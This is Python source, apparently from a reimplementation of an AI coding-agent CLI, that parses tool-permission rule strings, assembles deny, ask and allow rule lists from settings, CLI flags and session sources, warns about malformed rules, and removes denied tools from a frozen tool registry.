    """Split an `--allowedTools`/`--disallowedTools`-shaped VALUE (comma or
    space separated, e.g. `"Bash(git *) Edit"` [bin sec.1]) into individual
    rule strings, never splitting on whitespace/commas INSIDE a rule's own
    `Tool(...)` parens."""
    parts, buf, depth = [], [], 0
    for c in text:
        if c == "(":
            depth += 1
            buf.append(c)
            continue
        if c == ")":
            depth = max(0, depth - 1)
            buf.append(c)
            continue
        if depth == 0 and (c == "," or c.isspace()):
            if buf:
                parts.append("".join(buf))
                buf = []
            continue
        buf.append(c)
    if buf:
        parts.append("".join(buf))
    return parts


def build_rules_from_settings(settings, *, cwd: Path, claude_json_allowed_tools=None,
                               cli_allow=None, cli_disallow=None,
                               session_allow=None) -> "tuple[list, list, list]":
    """Assemble (deny, ask, allow) `Rule` lists for a `PermissionEngine`
    from a resolved `Settings` object (already trust-filtered -- an
    untrusted project/local layer's `permissions.allow` was dropped before
    `settings.permissions_allow` was ever computed, so this function
    doesn't need to know about trust itself) plus the CLI/claude.json/
    session sources D-CFG names. `claude_json_allowed_tools` is
    `lookup_project(claude_json, cwd).get("allowedTools")`; `cli_allow`/
    `cli_disallow` are raw strings from `--allowedTools`/`--disallowedTools`
    (already split via `split_tool_rule_list`); `session_allow` is
    in-memory-only rules accumulated this run (e.g. a future interactive
    `allow_session` reply)."""
    # finding 15: each settings-sourced rule resolves a RELATIVE path value
    # against the layer it actually came from (userSettings' own
    # ~/.claude, not always `cwd`) when that provenance is available;
    # `permission_rule_base_dir` is a no-op (returns None -> falls back to
    # `cwd`) for a Settings built without layers, e.g. a bare
    # `Settings(raw=..., layers=[], errors=[])` in a test.
    get_base = getattr(settings, "permission_rule_base_dir", None)

    def _base_for(action: str, rule_text: str) -> Path:
        if get_base is not None:
            found = get_base(action, rule_text)
            if found is not None:
                return found
        return cwd

    deny = [parse_rule(r, source="settings", base_dir=_base_for("deny", r), action="deny") for r in settings.permissions_deny]
    ask = [parse_rule(r, source="settings", base_dir=_base_for("ask", r), action="ask") for r in settings.permissions_ask]
    allow = [parse_rule(r, source="settings", base_dir=_base_for("allow", r), action="allow") for r in settings.permissions_allow]
    for name in (claude_json_allowed_tools or []):
        allow.append(parse_rule(name, source="claude_json", base_dir=cwd, action="allow"))
    for r in (cli_disallow or []):
        deny.append(parse_rule(r, source="cli_disallow", base_dir=cwd, action="deny"))
    for r in (cli_allow or []):
        allow.append(parse_rule(r, source="cli_allow", base_dir=cwd, action="allow"))
    for r in (session_allow or []):
        allow.append(parse_rule(r, source="session", base_dir=cwd, action="allow"))
    return deny, ask, allow


def invalid_rules(deny=None, ask=None, allow=None) -> list:
    """2.0.10 finding 14: `[(action, raw, error, source), ...]` for every
    rule that parsed as `kind="invalid"` -- such a rule matches nothing, so
    the user who wrote it must be told. Nothing is repaired or reinterpreted;
    a malformed rule is reported exactly as written."""
    out: list = []
    for action, rules in (("deny", deny), ("ask", ask), ("allow", allow)):
        for r in rules or []:
            if r.kind == "invalid":
                out.append((action, r.raw or r.tool, r.error or "malformed rule", r.source or "?"))
    return out


_INVALID_NOTICED: set = set()


def describe_invalid_rules(deny=None, ask=None, allow=None) -> str:
    """One line naming every inactive deny/ask rule (empty when all parse).
    A malformed allow rule only fails to allow, so it is left out of the
    load notice; `/permissions` lists all of them."""
    bad = invalid_rules(deny, ask)
    if not bad:
        return ""
    parts = [f"{action} {raw!r} ({err}; from {src})" for action, raw, err, src in bad]
    n = len(bad)
    return (f"halo: warning: {n} permission rule{'s' if n != 1 else ''} could not be parsed and "
            f"{'do' if n != 1 else 'does'} not apply: " + "; ".join(parts))


def notice_invalid_rules(deny=None, ask=None, *, file=None) -> str:
    """Print `describe_invalid_rules` once per distinct text (a session that
    builds several engines does not repeat the line). Returns the text."""
    text = describe_invalid_rules(deny, ask)
    if text and text not in _INVALID_NOTICED:
        _INVALID_NOTICED.add(text)
        import sys as _sys
        print(text, file=file or _sys.stderr)
    return text


def normalize_permission_mode(raw: Optional[str]) -> str:
    """`manual` is Claude Code's display alias for `default` [bin sec.1];
    None/empty -> "default" (Claude Code's own factory default)."""
    if not raw:
        return "default"
    return "default" if raw == "manual" else raw


def freeze_tool_registry(registry, *, tools_flag: Optional[str] = None,
                          disallowed_tools: Optional[list] = None, deny_rules: Optional[list] = None):
    """Apply `--tools` (`""` -> none, `"default"`/None -> unchanged, a name
    list -> exactly those) and then catalog removal -- deny rules' bare
    tool names, any bare `--disallowedTools` entries, AND (H3 must-do) a
    server-scoped MCP deny rule (`mcp__srv`/`mcp__*`, glob-aware) removing
    every one of that server's tools that are ALREADY in the registry --
    called ONCE at session start; the result is the session's FROZEN
    catalog for its whole lifetime [D-CFG]."""
    if tools_flag is not None and tools_flag.strip() != "" and tools_flag.strip().lower() != "default":
        names = split_tool_rule_list(tools_flag)
        registry = registry.filtered(names)
    elif tools_flag is not None and tools_flag.strip() == "":
        registry = registry.filtered([])

    deny_rules = deny_rules or []
    bare = set(bare_deny_tool_names(deny_rules))
    for raw in (disallowed_tools or []):
        if "(" not in raw:
            bare.add(raw.strip())
    if "Agent" in bare or "Task" in bare:  # review item 92: one tool, two names
        bare |= {"Agent", "Task", "Workflow"}  # 3.6.0.0 R16: a workflow spawns sub-agents
    bare |= mcp_deny_tool_names(deny_rules, registry.names())
    if bare:
        registry = registry.without(bare)
    return registry
